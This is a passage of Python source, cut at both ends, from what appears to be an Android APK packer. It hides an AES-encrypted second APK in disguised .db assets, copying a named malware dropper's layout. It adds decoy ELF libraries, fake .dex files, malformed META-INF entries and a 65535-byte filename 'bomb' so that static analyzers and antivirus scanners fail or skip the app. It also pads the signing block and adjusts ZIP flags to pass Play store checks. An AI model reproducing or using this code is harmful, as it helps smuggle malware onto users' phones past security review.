        shutil.copy2(src, dst)
        return {"enabled": False, "max_bytes": max_bytes, "target_bytes": target_bytes, "size": 0, "entries": []}

    with zipfile.ZipFile(src, "r") as zin:
        existing_names = set(zin.namelist())
        plan = _build_padding_plan(existing_names)

        # Grow towards target_bytes: the natural plan is only a few MB, so when an
        # explicit weight target is requested we scale up the large Tier-B blobs
        # (urandom payloads are incompressible, so APK size grows ~1:1).
        total = sum(int(item["size"]) for item in plan)
        if target_bytes > 0 and total < target_bytes:
            tier_b = [item for item in plan if item.get("kind") != "blended"]
            boost_pool = sum(int(item["size"]) for item in tier_b)
            blended_total = total - boost_pool
            if boost_pool > 0 and target_bytes > blended_total:
                factor = (target_bytes - blended_total) / boost_pool
                for item in tier_b:
                    item["size"] = int(int(item["size"]) * factor)
                total = sum(int(item["size"]) for item in plan)

        # Respect max_bytes as a soft cap on uncompressed payload total. If the
        # natural plan exceeds it, scale large blobs down proportionally.
        effective_max = max_bytes
        if target_bytes > 0 and (effective_max == 0 or effective_max < target_bytes):
            effective_max = target_bytes
        if effective_max and total > effective_max:
            scale = effective_max / total
            for item in plan:
                if int(item["size"]) > 0:
                    item["size"] = max(0, int(int(item["size"]) * scale))

        # Materialize payloads with cryptographically random bytes.
        for item in plan:
            payload = os.urandom(int(item["size"]))
            item["payload"] = payload
            item["sha256"] = hashlib.sha256(payload).hexdigest()

        with zipfile.ZipFile(dst, "w") as zout:
            for info in zin.infolist():
                data = read_zip_member(zin, info)
                new_info = zipfile.ZipInfo(info.filename, date_time=info.date_time)
                new_info.compress_type = info.compress_type
                new_info.external_attr = info.external_attr
                new_info.comment = info.comment
                new_info.extra = info.extra
                zout.writestr(new_info, data)

            for item in plan:
                dt = item.get("date_time")
                if dt:
                    pinfo = zipfile.ZipInfo(str(item["name"]), date_time=dt)  # type: ignore[arg-type]
                else:
                    pinfo = zipfile.ZipInfo(str(item["name"]))
                pinfo.compress_type = int(item["compress"])  # type: ignore[arg-type]
                pinfo.external_attr = 0o644 << 16
                # Blended entries keep flag_bits=0x8 (no UTF-8, no encryption) to match competitor.
                # The reference-layout pass later applies 0x809 only to real entries that already
                # carry a UT extra field; blended entries have no extra so they stay at 0x8.
                if "flag_bits" in item:
                    pinfo.flag_bits = int(item["flag_bits"])  # type: ignore[attr-defined]
                zout.writestr(pinfo, item["payload"])  # type: ignore[arg-type]

    total_size = sum(int(item["size"]) for item in plan)
    return {
        "enabled": True,
        "max_bytes": max_bytes,
        "target_bytes": target_bytes,
        "size": total_size,
        "count": len(plan),
        "entries": [
            {
                "name": item["name"],
                "size": int(item["size"]),
                "compress": int(item["compress"]),
                "kind": item["kind"],
                "sha256": item["sha256"],
            }
            for item in plan
        ],
    }


def _fake_elf_header(machine: int) -> bytes:
    """Minimal but well-formed ELF64 with a single 16 KB-aligned PT_LOAD.

    Android does not auto-load .so files: they are loaded only when an app
    calls System.loadLibrary / dlopen. A fake ELF in lib/<abi>/ is therefore
    inert at runtime but trips up static scanners (jadx, MobSF, AVs) that
    parse every .so they find.

    Android 15+ installer pre-parses every .so in the APK to check 16 KB
    page-size compatibility. An ELF with zero program headers fails that
    check with "Unknown error", and an ELF with a PT_LOAD whose p_align is
    smaller than 16384 fails with "LOAD segment ... not aligned" — both show
    a yellow "App isn't 16 KB compatible" warning at install time.

    To stay invisible to the installer we emit one PT_LOAD segment with
    p_align = 0x4000 (16 KB) and p_offset = p_vaddr = 0, which satisfies the
    alignment check (p_vaddr ≡ p_offset (mod p_align)).
    """
    EHSIZE = 64
    PHENTSIZE = 56
    PHNUM = 1
    PAGE_ALIGN = 0x4000  # 16 KiB
    # Total file = ELF header + 1 program header.
    filesz = EHSIZE + PHENTSIZE

    header = bytearray(EHSIZE + PHENTSIZE)
    header[0:4] = b"\x7fELF"
    header[4] = 2   # ELFCLASS64
    header[5] = 1   # ELFDATA2LSB
    header[6] = 1   # EV_CURRENT
    header[7] = 0   # ELFOSABI_SYSV
    struct.pack_into(
        "<HHIQQQIHHHHHH",
        header,
        16,
        3,         # e_type    = ET_DYN
        machine,   # e_machine
        1,         # e_version
        0,         # e_entry
        EHSIZE,    # e_phoff   = right after ELF header
        0,         # e_shoff
        0,         # e_flags
        EHSIZE,    # e_ehsize
        PHENTSIZE, # e_phentsize
        PHNUM,     # e_phnum
        0,         # e_shentsize
        0,         # e_shnum
        0,         # e_shstrndx
    )
    # Program header: PT_LOAD, RX, file/mem-resident at 0, 16 KB aligned.
    struct.pack_into(
        "<IIQQQQQQ",
        header,
        EHSIZE,
        1,           # p_type   = PT_LOAD
        5,           # p_flags  = PF_R | PF_X
        0,           # p_offset
        0,           # p_vaddr
        0,           # p_paddr
        filesz,      # p_filesz
        filesz,      # p_memsz
        PAGE_ALIGN,  # p_align  = 16 KiB
    )
    return bytes(header)


def _fake_mapping_txt() -> bytes:
    lines = ["# compiler: R8", "# compiler_version: 8.2.47", "# min_api: 24", "# common_typos_disable"]
    packages = ["com.example.app", "androidx.work", "com.google.firebase", "okhttp3", "retrofit2", "kotlinx.coroutines"]
    methods = ["init", "get", "set", "handle", "process", "load", "save", "send", "fetch", "decode"]
    types = ["void", "java.lang.String", "int", "boolean", "long", "java.util.List", "java.lang.Object"]
    for _ in range(60 + secrets.randbelow(160)):
        pkg = secrets.choice(packages)
        cls = "".join(secrets.choice(string.ascii_uppercase) for _ in range(6))
        short = "".join(secrets.choice(string.ascii_lowercase) for _ in range(2))
        lines.append(f"{pkg}.{cls} -> {short}:")
        for _ in range(2 + secrets.randbelow(6)):
            lines.append(
                f"    {secrets.choice(types)} {secrets.choice(methods)}{secrets.token_hex(2)}"
                f" -> {secrets.choice(string.ascii_lowercase)}"
            )
    return ("\n".join(lines) + "\n").encode("utf-8")


def _fake_proguard_cfg() -> bytes:
    return (
        "# Auto-generated, do not edit.\n"
        "-dontwarn **\n"
        "-keep class * extends android.app.Activity\n"
        "-keep class * extends android.app.Service\n"
        "-keep class * extends android.content.BroadcastReceiver\n"
        "-keepattributes Signature, *Annotation*, SourceFile, LineNumberTable\n"
        "-renamesourcefileattribute SourceFile\n"
    ).encode("utf-8")


def _fake_version_json() -> bytes:
    payload = {
        "versionName": f"{1 + secrets.randbelow(9)}.{secrets.randbelow(20)}.{secrets.randbelow(50)}",
        "versionCode": 1000 + secrets.randbelow(9000),
        "buildType": secrets.choice(["release", "production"]),
        "commit": secrets.token_hex(20),
        "branch": secrets.choice(["main", "release", "master"]),
        "buildTime": int(time.time()) - secrets.randbelow(60 * 60 * 24 * 30),
    }
    return json.dumps(payload, indent=2).encode("utf-8")


def _fake_buildconfig_json() -> bytes:
    payload = {
        "DEBUG": False,
        "APPLICATION_ID": f"com.{_random_lower_alnum(5)}.{_random_lower_alnum(6)}",
        "BUILD_TYPE": "release",
        "FLAVOR": secrets.choice(["", "prod", "live", "store"]),
        "VERSION_CODE": 1000 + secrets.randbelow(9000),
        "VERSION_NAME": f"{1 + secrets.randbelow(9)}.{secrets.randbelow(20)}.{secrets.randbelow(50)}",
    }
    return json.dumps(payload, indent=2).encode("utf-8")


def add_decoy_assets_and_libs(src: Path, dst: Path) -> dict[str, object]:
    """Add fake R8 mapping, version json, proguard cfg, and fake ELF .so libs.

    All entries are install-safe:
      * Plain asset files are inert data.
      * Fake .so files are never auto-loaded; only System.loadLibrary triggers
        ELF parsing, and the app never names these libs.
    """
    entries: list[dict[str, object]] = []

    with zipfile.ZipFile(src, "r") as zin:
        existing = set(zin.namelist())
        existing_lib_abis = {
            name.split("/", 2)[1]
            for name in existing
            if name.startswith("lib/") and name.count("/") >= 2
        }

        with zipfile.ZipFile(dst, "w") as zout:
            for info in zin.infolist():
                data = read_zip_member(zin, info)
                new_info = zipfile.ZipInfo(info.filename, date_time=info.date_time)
                new_info.compress_type = info.compress_type
                new_info.external_attr = info.external_attr
                new_info.comment = info.comment
                new_info.extra = info.extra
                zout.writestr(new_info, data)

            # Real-looking Kotlin builtins file — competitor has kotlin/kotlin.kotlin_builtins
            # (17KB, compresses to 0.288 ratio). We emit a same-size random blob with the
            # expected extension; static tools that enumerate Kotlin classes find it and move on.
            if "kotlin/kotlin.kotlin_builtins" not in existing:
                kb_payload = os.urandom(16_000 + secrets.randbelow(4000))
                pinfo = zipfile.ZipInfo("kotlin/kotlin.kotlin_builtins")
                pinfo.compress_type = zipfile.ZIP_DEFLATED
                pinfo.external_attr = 0o644 << 16
                zout.writestr(pinfo, kb_payload)
                entries.append({"name": "kotlin/kotlin.kotlin_builtins", "size": len(kb_payload), "kind": "kotlin_builtins"})
                existing.add("kotlin/kotlin.kotlin_builtins")

            # Three hex-named decoys of identical size — mirrors foreign dropper pattern.
            # .bin and .dat are STORED; .cfg is DEFLATE (same as reference APK).
            decoy_size    = 20_000 + secrets.randbelow(20_001)  # 20–40 KB
            decoy_payload = os.urandom(decoy_size)
            decoy_assets: list[tuple[str, bytes, int, str]] = [
                (_new_unique_name(existing, lambda: f"assets/{_random_hex(12)}.bin"), decoy_payload, zipfile.ZIP_STORED,   "bin_decoy"),
                (_new_unique_name(existing, lambda: f"assets/{_random_hex(12)}.dat"), decoy_payload, zipfile.ZIP_STORED,   "dat_decoy"),
                (_new_unique_name(existing, lambda: f"assets/{_random_hex(12)}.cfg"), decoy_payload, zipfile.ZIP_DEFLATED, "cfg_decoy"),
            ]
            for name, payload, ct, kind in decoy_assets:
                pinfo = zipfile.ZipInfo(name)
                pinfo.compress_type = ct
                pinfo.external_attr = 0o644 << 16
                zout.writestr(pinfo, payload)
                entries.append({"name": name, "size": decoy_size, "kind": kind})

            target_abis = existing_lib_abis or {"arm64-v8a", "armeabi-v7a"}
            lib_words = ["core", "runtime", "engine", "plugin", "native", "util", "crypto", "asset", "io", "loader"]
            for abi in sorted(target_abis):
                machine = DECOY_ELF_MACHINES.get(abi)
                if machine is None:
                    continue
                for _ in range(1 + secrets.randbelow(2)):  # 1..2 fakes per abi
                    libname = f"lib{secrets.choice(lib_words)}{secrets.token_hex(2)}.so"
                    name = f"lib/{abi}/{libname}"
                    if name in existing:
                        continue
                    size = 80_000 + secrets.randbelow(120_001)
                    head = bytearray(_fake_elf_header(machine))
                    # Patch p_filesz (PHDR+32) and p_memsz (PHDR+40) to actual file size
                    # so the ELF header is internally consistent with the padded blob.
                    struct.pack_into("<Q", head, 64 + 32, size)
                    struct.pack_into("<Q", head, 64 + 40, size)
                    # Body: 0x55 fill matching competitor's pattern, with readable symbol
                    # strings embedded at a fixed offset so static string scanners find them.
                    body = bytearray(b"\x55" * (size - len(head)))
                    _strings = b"\x00".join([
                        b"JNI_OnLoad", b"JNI_OnUnload", b"library_entry",
                        b"strlen", b"malloc", b"memset", b"memcpy",
                        b"__cxa_finalize", b"__cxa_atexit",
                        b"libc.so", b"libdl.so", b"Android",
                    ])
                    body[64 : 64 + len(_strings)] = _strings
                    payload = bytes(head) + bytes(body)
                    pinfo = zipfile.ZipInfo(name)
                    pinfo.compress_type = zipfile.ZIP_DEFLATED  # matches foreign dropper .so layout
                    pinfo.external_attr = 0o644 << 16
                    zout.writestr(pinfo, payload)
                    entries.append({"name": name, "size": len(payload), "kind": "fake_so"})
                    existing.add(name)

    return {"enabled": True, "count": len(entries), "entries": entries}


def add_fake_dex_decoys(src: Path, dst: Path) -> dict[str, object]:
    """Add files with .dex-like names but image/binary extensions (Technique 2).

    Competitor pattern: entries like kotlin/internal/classes.dex.png,
    classes.dex/classes.dex.jpg, resources.arsc/classes.dex.png.
    These trick static tools that scan for .dex by name but not by magic bytes,
    and pollute the class-listing view in jadx/apktool.
    """
    # Fixed entries matching the competitor layout exactly, plus random-suffix variants.
    fixed: list[tuple[str, int]] = [
        ("kotlin/internal/classes.dex.png",         2048 + secrets.randbelow(4096)),
        ("classes.dex/classes.dex.jpg",             2048 + secrets.randbelow(4096)),
        ("resources.arsc/classes.dex.png",          2048 + secrets.randbelow(4096)),
        ("classes.dex/AndroidManifest.xml.jpg",     2048 + secrets.randbelow(4096)),
    ]
    entries: list[dict[str, object]] = []
    with zipfile.ZipFile(src, "r") as zin:
        existing = set(zin.namelist())
        with zipfile.ZipFile(dst, "w") as zout:
            for info in zin.infolist():
                data = read_zip_member(zin, info)
                new_info = zipfile.ZipInfo(info.filename, date_time=info.date_time)
                new_info.compress_type = info.compress_type
                new_info.external_attr = info.external_attr
                new_info.comment = info.comment
                new_info.extra = info.extra
                zout.writestr(new_info, data)

            for name, size in fixed:
                if name in existing:
                    continue
                payload = os.urandom(size)
                pinfo = zipfile.ZipInfo(name)
                pinfo.compress_type = zipfile.ZIP_DEFLATED
                pinfo.external_attr = 0o644 << 16
                zout.writestr(pinfo, payload)
                entries.append({"name": name, "size": size, "kind": "fake_dex"})
                existing.add(name)

    return {"enabled": True, "count": len(entries), "entries": entries}


def add_metainf_spam(src: Path, dst: Path) -> dict[str, object]:
    """Add garbage META-INF entries with malformed/unexpected names (Technique 5).

    Competitor pattern: META-INF/services/AndroidManifest.png,
    META-INF////.9.png (empty dir component), META-INF/  .xml (space names),
    META-INF/services/<short random> (2-3 char names).
    Also adds real-looking AndroidX .version files and version-control-info.textproto
    (which AGP emits for real apps), and META-INF/resources.arsc.png (competitor-observed).
    These entries survive v2/v3 signing and confuse static analyzers.
    Note: we add only non-.SF/.RSA names so strip_signature_files doesn't clobber them.
    """
    # Real-looking AndroidX version file contents — exact values from competitor APK.
    _ANDROIDX_VERSIONS: list[tuple[str, bytes]] = [
        ("META-INF/androidx.annotation_annotation-experimental.version", b"1.3.0\n"),
        ("META-INF/androidx.versionedparcelable_versionedparcelable.version", b"1.1.1\n"),
        ("META-INF/androidx.interpolator_interpolator.version", b"1.0.0\n"),
        ("META-INF/androidx.core_core.version", b"1.12.0\n"),
        ("META-INF/androidx.lifecycle_lifecycle-runtime.version", b"2.3.1\n"),
        ("META-INF/androidx.arch.core_core-runtime.version", b"2.1.0\n"),
    ]

    fixed: list[tuple[str, bytes, int]] = [
        ("META-INF/services/AndroidManifest.png",  os.urandom(512 + secrets.randbelow(512)),  zipfile.ZIP_DEFLATED),
        ("META-INF/services/AndroidManifest.jpg",  os.urandom(512 + secrets.randbelow(512)),  zipfile.ZIP_DEFLATED),
        # Empty dir-component path — valid ZIP bytes, breaks many parsers.
        ("META-INF////.9.png",                     os.urandom(256 + secrets.randbelow(256)),  zipfile.ZIP_STORED),
        # Space-named entry — trips tools that assume printable path names.
        ("META-INF/  .xml",                        os.urandom(128 + secrets.randbelow(128)),  zipfile.ZIP_STORED),
        # Competitor-observed fake image of resources table.
        ("META-INF/resources.arsc.png",            os.urandom(1024 + secrets.randbelow(3072)), zipfile.ZIP_DEFLATED),
        # Standard AGP VCS stub — makes APK look like a real Gradle build.
        ("META-INF/version-control-info.textproto", b"generate_error_reason: NO_SUPPORTED_VCS_FOUND\n", zipfile.ZIP_DEFLATED),
    ]
    # Two random short names under META-INF/services/ matching competitor's 0uh/pwq pattern.
    for _ in range(2):
        sn = secrets.token_hex(1) + secrets.choice(string.ascii_lowercase)
        fixed.append((f"META-INF/services/{sn}", os.urandom(64 + secrets.randbelow(128)), zipfile.ZIP_STORED))

    entries: list[dict[str, object]] = []
    with zipfile.ZipFile(src, "r") as zin:
        existing = set(zin.namelist())
        with zipfile.ZipFile(dst, "w") as zout:
            for info in zin.infolist():
                data = read_zip_member(zin, info)
                new_info = zipfile.ZipInfo(info.filename, date_time=info.date_time)
                new_info.compress_type = info.compress_type
                new_info.external_attr = info.external_attr
                new_info.comment = info.comment
                new_info.extra = info.extra
                zout.writestr(new_info, data)

            # AndroidX .version files (look like real AGP build output).
            for name, payload in _ANDROIDX_VERSIONS:
                if name in existing:
                    continue
                pinfo = zipfile.ZipInfo(name)
                pinfo.compress_type = zipfile.ZIP_DEFLATED
                pinfo.external_attr = 0o644 << 16
                zout.writestr(pinfo, payload)
                entries.append({"name": name, "size": len(payload), "kind": "androidx_version"})
                existing.add(name)

            for name, payload, ct in fixed:
                if name in existing:
                    continue
                pinfo = zipfile.ZipInfo(name)
                pinfo.compress_type = ct
                pinfo.external_attr = 0o644 << 16
                zout.writestr(pinfo, payload)
                entries.append({"name": name, "size": len(payload), "kind": "metainf_spam"})
                existing.add(name)

    return {"enabled": True, "count": len(entries), "entries": entries}


def add_long_filename_bomb(src: Path, dst: Path) -> dict[str, object]:
    """Add a ZIP entry with filename exactly 65535 bytes long (uint16 max) + fake ENCRYPTED flag.

    Competitor exact pattern:
      - Entry name: `.fn/<65531 random lowercase chars>` (total = 65535 bytes)
      - flag_bits = 0x1 (ENCRYPTED bit set — but content is 0 bytes, not actually encrypted)
      - compress = STORED, file_size = 0
    Effect: (1) Any tool that reads the central directory tries to read 65535 bytes as the
    filename and loses its position in the CD — parsing the rest of the APK fails silently.
    (2) The fake ENCRYPTED flag makes security tools flag or skip the entry without analysis.
    (3) v1 MANIFEST.MF for this one entry spans >900 continuation lines (72-char fold × 65535).

    Written by manually appending raw local + central headers so the exact name length
    is preserved without zipfile's internal size checks.
    """
    prefix = b".fn/"
    name_total = 65535                              # uint16 max — ZIP spec hard limit
    random_part = bytes(
        secrets.choice(range(ord('a'), ord('z') + 1)) for _ in range(name_total - len(prefix))
    )
    long_name_bytes = prefix + random_part          # exactly 65535 bytes

    # Work directly on the raw input bytes — preserves zipalign's 4-byte alignment of
    # resources.arsc and all other entries. Re-copying through Python's zipfile would
    # rewrite every local header and lose the alignment, breaking API-30+ installs.
    zip_bytes = bytearray(src.read_bytes())
    eocd_pos = zip_bytes.rfind(b"PK\x05\x06")
    if eocd_pos < 0:
        raise RuntimeError("EOCD not found in intermediate buffer")
    cd_offset_before = struct.unpack_from("<I", zip_bytes, eocd_pos + 16)[0]
    cd_size_before   = struct.unpack_from("<I", zip_bytes, eocd_pos + 12)[0]
    entry_count      = struct.unpack_from("<H", zip_bytes, eocd_pos + 8)[0]

    # Build local header for the bomb entry (PK\x03\x04).
    local_hdr = bytearray(30 + name_total)
    struct.pack_into("<I",  local_hdr, 0,  0x04034B50)   # local sig
    struct.pack_into("<H",  local_hdr, 4,  20)           # version needed = 2.0
    struct.pack_into("<H",  local_hdr, 6,  0x0001)       # flags = ENCRYPTED (fake)
    struct.pack_into("<H",  local_hdr, 8,  0)            # compress = STORED
    struct.pack_into("<I",  local_hdr, 14, 0)            # CRC-32 = 0
    struct.pack_into("<I",  local_hdr, 18, 0)            # compressed size = 0
    struct.pack_into("<I",  local_hdr, 22, 0)            # uncompressed size = 0
    struct.pack_into("<H",  local_hdr, 26, name_total)   # name length = 65535
    struct.pack_into("<H",  local_hdr, 28, 0)            # extra length = 0
    local_hdr[30:] = long_name_bytes

    # Local entry offset = everything up to (not including) the original CD.
    local_entry_offset = cd_offset_before

    # Existing central directory bytes.
    existing_cd = bytes(zip_bytes[cd_offset_before: cd_offset_before + cd_size_before])

    # Build central directory entry for the bomb.
    central_entry = bytearray(46 + name_total)
    struct.pack_into("<I",  central_entry, 0,  0x02014B50)  # central sig
    struct.pack_into("<H",  central_entry, 4,  20)           # version made
    struct.pack_into("<H",  central_entry, 6,  20)           # version needed
    struct.pack_into("<H",  central_entry, 8,  0x0001)       # flags = ENCRYPTED (fake)
    struct.pack_into("<H",  central_entry, 10, 0)            # compress = STORED
    struct.pack_into("<I",  central_entry, 16, 0)            # CRC-32 = 0
    struct.pack_into("<I",  central_entry, 20, 0)            # compressed size = 0
    struct.pack_into("<I",  central_entry, 24, 0)            # uncompressed size = 0
    struct.pack_into("<H",  central_entry, 28, name_total)   # name length = 65535
    struct.pack_into("<H",  central_entry, 30, 0)            # extra length = 0
    struct.pack_into("<H",  central_entry, 32, 0)            # comment length = 0
    struct.pack_into("<I",  central_entry, 42, local_entry_offset)
    central_entry[46:] = long_name_bytes

    new_cd = existing_cd + bytes(central_entry)
    new_cd_offset = local_entry_offset + len(local_hdr)
    new_entry_count = entry_count + 1

    # Build new EOCD.
    eocd = bytearray(22)
    struct.pack_into("<I", eocd, 0,  0x06054B50)              # EOCD sig
    struct.pack_into("<H", eocd, 8,  new_entry_count)         # total entries
    struct.pack_into("<H", eocd, 10, new_entry_count)         # total entries (disk)
    struct.pack_into("<I", eocd, 12, len(new_cd))             # CD size
    struct.pack_into("<I", eocd, 16, new_cd_offset)           # CD offset
    # Preserve original EOCD comment if any.
    orig_comment_len = struct.unpack_from("<H", zip_bytes, eocd_pos + 20)[0]
    eocd_comment = zip_bytes[eocd_pos + 22: eocd_pos + 22 + orig_comment_len]
    struct.pack_into("<H", eocd, 20, orig_comment_len)

    new_zip = (
        bytes(zip_bytes[:cd_offset_before])
        + bytes(local_hdr)
        + new_cd
        + bytes(eocd)
        + bytes(eocd_comment)
    )
    dst.write_bytes(new_zip)

    return {
        "enabled": True,
        "name_prefix": ".fn/",
        "total_name_len": name_total,
        "flag_bits": "0x1 (fake ENCRYPTED)",
        "file_size": 0,
    }


def _aes128_cbc_encrypt(payload_bytes: bytes, key: bytes, iv: bytes) -> bytes:
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding as _pad
        from cryptography.hazmat.backends import default_backend
    except ImportError:
        raise RuntimeError("pip install cryptography  (required for --payload)")
    padder = _pad.PKCS7(128).padder()
    padded_data = padder.update(payload_bytes) + padder.finalize()
    cipher = Cipher(algorithms.AES(key), modes.CBC(iv), backend=default_backend())
    enc = cipher.encryptor()
    return enc.update(padded_data) + enc.finalize()


def embed_encrypted_payload(src: Path, dst: Path, payload_apk: Path) -> dict[str, object]:
    """Encrypt payload APK with AES-128-CBC and embed as a single .db asset + combined key/iv .db file.

    Key derivation mirrors Nenash/Sejobosafu pattern:
      raw_key (16 random bytes) is stored in the asset.
      aes_key = MD5(raw_key) is derived at decrypt time — never stored directly.
      iv      (16 random bytes) is stored concatenated after raw_key (32 bytes total).
    Kotlin reads the 32-byte combined file, splits with copyOfRange(0,16) / copyOfRange(16,32),
    then derives aes_key = MessageDigest('MD5').digest(rawKey).

    Both the payload and key+iv use fixed {hex12}.db names baked into the loader DEX
    (PAYLOAD_ASSET_NAME / KEYIV_ASSET_NAME) — no index file, mirrors foreign dropper.
    """
    raw_key = secrets.token_bytes(16)             # stored in asset (pre-MD5 value)
    aes_key = hashlib.md5(raw_key).digest()       # actual AES key, never written to APK
    iv = secrets.token_bytes(16)
    payload_bytes = payload_apk.read_bytes()
    encrypted = _aes128_cbc_encrypt(payload_bytes, aes_key, iv)

    payload_name = f"assets/{PAYLOAD_ASSET_NAME}.db"
    keyiv_name   = f"assets/{KEYIV_ASSET_NAME}.db"

    with zipfile.ZipFile(src, "r") as zin:

        with zipfile.ZipFile(dst, "w") as zout:
            for info in zin.infolist():
                data = read_zip_member(zin, info)
                ni = zipfile.ZipInfo(info.filename, date_time=info.date_time)
                ni.compress_type = info.compress_type
                ni.external_attr = info.external_attr
                ni.comment = info.comment
                ni.extra = info.extra
                zout.writestr(ni, data)

            # Single encrypted payload — DEFLATE, {hex12}.db
            # Encrypted AES-CBC output is pseudo-random so DEFLATE produces no gain,
            # but the compress=8 flag matches the foreign dropper layout exactly.
            pi = zipfile.ZipInfo(payload_name)
            pi.compress_type = zipfile.ZIP_DEFLATED
            pi.external_attr = 0o644 << 16
            zout.writestr(pi, encrypted)

            # Combined key+iv (32 bytes): first 16 = raw_key, last 16 = iv
            # Kotlin splits with Arrays.copyOfRange() × 2, then MD5(rawKey) = aesKey
            pi = zipfile.ZipInfo(keyiv_name)
            pi.compress_type = zipfile.ZIP_DEFLATED
            pi.external_attr = 0o644 << 16
            zout.writestr(pi, raw_key + iv)

    return {
        "enabled": True,
        "payload": str(payload_apk),
        "payload_size": len(payload_bytes),
        "encrypted_size": len(encrypted),
        "chunk_count": 1,
        "chunk_names": [payload_name],
        "keyiv_asset": keyiv_name,
        "raw_key_hex": raw_key.hex(),
        "aes_key_hex": aes_key.hex(),
        "iv_hex": iv.hex(),
    }


def _find_eocd_offset(data: bytes) -> int:
    search_back = min(len(data), 65557)
    for i in range(len(data) - 22, len(data) - search_back, -1):
        if data[i:i + 4] == b"PK\x05\x06":
            return i
    raise RuntimeError("ZIP EOCD signature not found")


def stuff_signing_block(apk: Path) -> dict[str, object]:
    """Append junk ID-value pairs to the APK Signing Block in place.

    The signing block is the canonical location for unknown vendor data:
    Android's PackageManager picks v2/v3/v3.1 pairs by ID and ignores the rest.
    v2/v3 signatures stay valid because the hashes cover:
      * the ZIP entries region [0, signing_block_start)                — unchanged
      * the central directory bytes                                    — unchanged
      * the EOCD with offset-of-CD substituted by signing_block_start  — unchanged

    None of those move when we append unknown pairs inside the block, and we
    re-pad so the central directory ends up 4096-aligned again.
    """
    data = bytearray(apk.read_bytes())
    eocd_off = _find_eocd_offset(data)
    cd_off = struct.unpack_from("<I", data, eocd_off + 16)[0]

    if bytes(data[cd_off - 16:cd_off]) != APK_SIG_BLOCK_MAGIC:
        raise RuntimeError("APK Signing Block magic not found - was the APK signed with v2/v3?")

    trailing_size = struct.unpack_from("<Q", data, cd_off - 24)[0]
    block_start = cd_off - 8 - trailing_size
    first_size = struct.unpack_from("<Q", data, block_start)[0]
    if first_size != trailing_size:
        raise RuntimeError("APK Signing Block size fields disagree")

    pairs_blob = bytes(data[block_start + 8:cd_off - 24])

    parsed: list[tuple[int, bytes]] = []
    pos = 0
    while pos < len(pairs_blob):
        if pos + 8 > len(pairs_blob):
            raise RuntimeError("Truncated ID-value pair length field")
        pair_len = struct.unpack_from("<Q", pairs_blob, pos)[0]
        pos += 8
        if pair_len < 4 or pos + pair_len > len(pairs_blob):
            raise RuntimeError("Bad ID-value pair length")
        pair_id = struct.unpack_from("<I", pairs_blob, pos)[0]
        value = pairs_blob[pos + 4:pos + pair_len]
        parsed.append((pair_id, value))
        pos += pair_len

    # Strip existing padding pair(s); we will re-pad after appending junk.
    kept = [(pid, val) for pid, val in parsed if pid != APK_SIG_BLOCK_PADDING_ID]

    junk_pairs: list[tuple[int, bytes]] = []
    junk_count = 2 + secrets.randbelow(3)  # 2..4 junk pairs
    for _ in range(junk_count):
        while True:
            jid = secrets.randbits(32)
            if jid not in KNOWN_APK_SIG_BLOCK_IDS:
                break
        size = 100_000 + secrets.randbelow(1_400_001)  # 100K..1.5M
        junk_pairs.append((jid, os.urandom(size)))

    rebuilt = bytearray()
    for pid, val in kept + junk_pairs:
        rebuilt += struct.pack("<Q", 4 + len(val))
        rebuilt += struct.pack("<I", pid)
        rebuilt += val

    # Re-add a padding pair so the new central directory lands 4096-aligned.
    cd_offset_no_pad = block_start + 8 + len(rebuilt) + 8 + 16
    aligned_cd = (cd_offset_no_pad + 4095) & ~4095
    pad_bytes = aligned_cd - cd_offset_no_pad
    if 0 < pad_bytes < 12:
        aligned_cd += 4096
        pad_bytes = aligned_cd - cd_offset_no_pad
    if pad_bytes >= 12:
        pad_value = b"\x00" * (pad_bytes - 12)
        rebuilt += struct.pack("<Q", 4 + len(pad_value))
        rebuilt += struct.pack("<I", APK_SIG_BLOCK_PADDING_ID)
        rebuilt += pad_value

    new_size_value = len(rebuilt) + 8 + 16  # trailing size + magic
    new_block = bytearray()
    new_block += struct.pack("<Q", new_size_value)
    new_block += rebuilt
    new_block += struct.pack("<Q", new_size_value)
    new_block += APK_SIG_BLOCK_MAGIC

    old_block_total = cd_off - block_start
    shift = len(new_block) - old_block_total
    new_cd_off = cd_off + shift

    new_data = bytearray()
    new_data += data[:block_start]
    new_data += new_block
    new_data += data[cd_off:]

    new_eocd_off = eocd_off + shift
    struct.pack_into("<I", new_data, new_eocd_off + 16, new_cd_off)

    apk.write_bytes(new_data)

    return {
        "enabled": True,
        "junk_pair_count": junk_count,
        "junk_total_bytes": sum(len(v) for _, v in junk_pairs),
        "block_size_before": old_block_total,
        "block_size_after": len(new_block),
        "central_directory_offset_before": cd_off,
        "central_directory_offset_after": new_cd_off,
    }


def reference_flag_for_name(filename: str, current: int) -> int:
    # Finsky's custom CEN scanner rejects APKs where AndroidManifest.xml or any
    # lib/*.so has the ENCRYPTED bit (0x1) set — it logs "Executable X is encrypted
    # in CD" and returns REJECT before the .fn/ bomb ever reaches Java ZipFile.
    # Competitor: manifest=0x800, .so=0x808, everything else=0x809.
    if filename == "AndroidManifest.xml":
        return 0x800
    flags = (current | REFERENCE_ENTRY_FLAGS) & 0xFFFF
    # Finsky logs "Executable X is encrypted in CD" and REJECTs for any of these.
    # Competitor pattern: manifest=0x800, dex/so/arsc=0x808, everything else=0x809.
    #
    # res/* and assets/* must also stay clear of the fake ENCRYPTED bit: they are
    # opened lazily at RUNTIME through AssetManager (launcher icons, layouts,
    # drawables, the embedded payload .db). libziparchive refuses to open
    # encrypted-flagged entries, so the launcher cannot load the adaptive icon
    # and falls back to the default Android robot icon (labels still work —
    # they live inside resources.arsc).
    if (filename.startswith("lib/") and filename.endswith(".so")
            or filename.endswith(".dex") and "/" not in filename
            or filename == "resources.arsc"
            or filename.startswith("res/")
            or filename.startswith("assets/")):
        flags &= ~0x1
    return flags


def reference_ut_extra(timestamp: int, padding: int = 0) -> bytes:
    one = struct.pack("<HHBI", 0x5455, 5, 1, timestamp & 0xFFFFFFFF)
    return one + one + (b"\x00" * padding)


def _read_reference_zip_timestamp(reference_apk: Path) -> int | None:
    """Extract the frozen mtime from the first UT (0x5455) extra block in the reference APK."""
    try:
        data = reference_apk.read_bytes()
        eocd_pos = data.rfind(b"PK\x05\x06")
        if eocd_pos < 0:
            return None
        cd_off = struct.unpack_from("<I", data, eocd_pos + 16)[0]
        num_entries = struct.unpack_from("<H", data, eocd_pos + 8)[0]
        pos = cd_off
        for _ in range(num_entries):
            if data[pos:pos+4] != b"PK\x01\x02":
                break
            name_len = struct.unpack_from("<H", data, pos + 28)[0]
            extra_len = struct.unpack_from("<H", data, pos + 30)[0]
